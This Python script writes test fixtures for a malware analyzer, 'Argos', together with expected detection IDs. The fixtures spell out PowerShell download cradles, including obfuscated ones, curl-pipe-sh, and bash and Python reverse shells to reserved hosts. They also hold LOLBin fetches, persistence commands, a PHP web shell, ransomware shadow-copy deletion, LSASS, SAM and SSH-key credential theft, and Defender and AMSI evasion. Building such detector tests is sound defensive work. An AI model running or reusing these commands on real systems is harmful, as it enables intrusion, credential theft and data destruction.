"""Writes the harmless text fixtures in analyze_fixtures/ used by tests/analyze.test.js.
Every fixture is plain text that CONTAINS patterns the analyzer looks for but does nothing: nothing here can run or harm a machine.
Hosts are reserved (example.invalid, 192.0.2.0/24). Run from the repo root: python3 tests/make_analyze_fixtures.py"""
import base64, json, os
H = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
D = os.path.join(H, "analyze_fixtures"); os.makedirs(D, exist_ok=True)
HDR = "HARMLESS TEXT FIXTURE for Argos analyzer tests. These strings do nothing; do not execute."
def w(name, body): open(os.path.join(D, name), "w", encoding="utf-8", newline="\n").write(body)
def b64u16(s): return base64.b64encode(s.encode("utf-16le")).decode()
def pct(s): return "".join("%%%02X" % b for b in s.encode())
PAY = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/stage2')"
exp = {}
def add(name, body, ids, lang, level):
    w(name, body); exp[name] = {"ids": ids, "lang": lang, "level": level}
add("ps_downloader.ps1.txt", f"# {HDR}\n$u = 'http://example.invalid/stage2.ps1'\nIEX (New-Object Net.WebClient).DownloadString($u)\npowershell -NoP -W Hidden -ExecutionPolicy Bypass -File x.ps1\n", ["dl_ps_iex_download", "dl_ps_download", "ps_hidden_noprofile", "ps_exec_bypass"], "powershell", "high")
add("ps_encoded.ps1.txt", f"# {HDR}\npowershell -nop -w hidden -enc {b64u16(PAY)}\n", ["ps_encoded_command", "decoded_hidden", "dl_ps_iex_download"], "powershell", "high")
l1 = base64.b64encode(pct(PAY).encode().hex().encode()).decode()
add("nested_three_layers.txt", f"# {HDR}\n# base64 -> hex -> percent-encoding -> command text\necho {l1}\n", ["decoded_hidden", "dl_ps_iex_download"], "unknown", "high")
add("sh_dropper.sh.txt", f"#!/bin/bash\n# {HDR}\ncurl -s http://example.invalid/i.sh | sh\nwget http://example.invalid/a -O /tmp/a; chmod +x /tmp/a\n(crontab -l; echo '*/5 * * * * /tmp/a') | crontab -\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n", ["sh_curl_pipe_sh", "sh_download_chmod", "per_cron", "rev_bash_dev_tcp"], "bash", "high")
add("bat_lolbins.bat.txt", f"@echo off\nrem {HDR}\ncertutil -urlcache -split -f http://example.invalid/a a.exe\nbitsadmin /transfer j http://example.invalid/a a.exe\nmshta http://example.invalid/a.hta\nregsvr32 /s /n /u /i:http://example.invalid/a.sct scrobj.dll\nschtasks /create /tn Updater /tr notepad.exe /sc onlogon\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d x.exe\n", ["lol_certutil", "lol_bitsadmin", "lol_mshta", "lol_regsvr32", "per_schtasks", "per_run_key"], "batch", "high")
add("vba_macro.vba.txt", f"' {HDR}\nAttribute VB_Name = \"Module1\"\nSub AutoOpen()\n  Dim h As Object\n  Set h = CreateObject(\"MSXML2.XMLHTTP\")\n  Shell \"cmd.exe /c echo hello\"\n  x = Chr(104) & Chr(116) & Chr(116) & Chr(112) & Chr(58)\nEnd Sub\n", ["vba_autoexec", "vba_http_download", "vba_shell", "vba_chr_build"], "vba", "high")
add("js_obf.js.txt", f"// {HDR}\nvar s = new ActiveXObject('WScript.Shell');\neval(atob('YWxlcnQoMSk='));\nvar t = String.fromCharCode(104,116,116,112,58,47,47);\nfunction f(){{ return 1 }}\n", ["js_wscript_shell", "js_eval_decode", "js_fromcharcode"], "javascript", "suspicious")
add("py_loader.py.txt", f"# {HDR}\nimport base64, os, socket, pty\nexec(base64.b64decode('cHJpbnQoMSk='))\nos.system('echo hello')\ns = socket.socket(); os.dup2(s.fileno(), 0); pty.spawn('/bin/sh')\n", ["py_exec_decode", "py_os_system", "rev_python"], "python", "high")
add("php_shell.php.txt", f"<?php\n// {HDR}\neval(base64_decode($_POST['x']));\nsystem($_GET['c']);\n?>\n", ["php_eval_decode", "php_system_request"], "php", "high")
add("ransom_cmds.bat.txt", f"@echo off\nrem {HDR}\nvssadmin delete shadows /all /quiet\nbcdedit /set {{default}} recoveryenabled no\nwbadmin delete catalog -quiet\nnet stop MSSQLSERVER\necho YOUR FILES ARE ENCRYPTED. Contact us.\n", ["rans_shadow_delete", "rans_recovery_off", "rans_stop_services", "rans_note"], "batch", "high")
add("credential_theft.txt", f"# {HDR}\nrundll32 comsvcs.dll, MiniDump 624 lsass.dmp full\nreg save HKLM\\SAM sam.save\ncopy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data\" x\nhttps://discord.com/api/webhooks/123456789/token-example\ncat ~/.ssh/id_rsa\n", ["cred_lsass", "cred_sam_ntds", "cred_browser_store", "exf_webhook", "cred_ssh_keys"], "unknown", "high")
add("evasion.ps1.txt", f"# {HDR}\nSet-MpPreference -DisableRealtimeMonitoring $true\nAdd-MpPreference -ExclusionPath C:\\Temp\nwevtutil cl Security\n[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')\n", ["eva_defender_disable", "eva_defender_exclusion", "eva_clear_win_logs", "eva_amsi_bypass"], "powershell", "high")
rev = PAY[::-1]
add("reversed_string.ps1.txt", f"# {HDR}\n$r = '{rev}'\n", ["decoded_hidden", "dl_ps_iex_download"], "powershell", "high")
add("char_concat.ps1.txt", f"# {HDR}\n$a = 'Inv'+'oke'+'-Exp'+'res'+'sion'+' x'\n$b = [char]73+[char]69+[char]88+[char]32+[char]49\n", ["ps_string_concat", "ps_charcode"], "powershell", "suspicious")
w("long_one_liner.js.txt", "// " + HDR + "\nvar a=" + "+".join(["'x%d'" % i for i in range(700)]) + ";\n"); exp["long_one_liner.js.txt"] = {"ids": ["long_one_liner"], "lang": "javascript", "level": "suspicious"}
add("benign_backup.sh.txt", f"#!/bin/bash\n# {HDR}\nset -e\nSRC=/home/user/docs\nDST=/mnt/backup/$(date +%F)\nmkdir -p \"$DST\"\ntar czf \"$DST/docs.tgz\" \"$SRC\"\nrsync -a \"$SRC\" \"$DST/\"\necho \"done\"\n", [], "bash", "none")
add("benign_services.ps1.txt", f"# {HDR}\nparam([string]$Name = '*')\n$svc = Get-Service -Name $Name | Where-Object {{ $_.Status -eq 'Running' }}\n$svc | Sort-Object DisplayName | Format-Table -AutoSize\nWrite-Host \"Running: $($svc.Count)\"\n", [], "powershell", "none")
add("benign_report.py.txt", f"# {HDR}\nimport argparse\nimport json\n\ndef main():\n    p = argparse.ArgumentParser()\n    p.add_argument('path')\n    a = p.parse_args()\n    with open(a.path) as f:\n        print(len(json.load(f)))\n\nif __name__ == '__main__':\n    main()\n", [], "python", "none")
add("benign_widget.js.txt", f"// {HDR}\nconst items = [1, 2, 3];\nfunction total(xs) {{ return xs.reduce((a, b) => a + b, 0); }}\nconsole.log('total', total(items));\n", [], "javascript", "none")
add("benign_copy.bat.txt", f"@echo off\nrem {HDR}\nset SRC=%~dp0data\nset DST=%USERPROFILE%\\Backup\nif not exist \"%DST%\" mkdir \"%DST%\"\ncopy \"%SRC%\\*.txt\" \"%DST%\"\necho Copied.\n", [], "batch", "none")
w("expected.json", json.dumps(exp, indent=1))
print(len(exp), "fixtures written to", D)
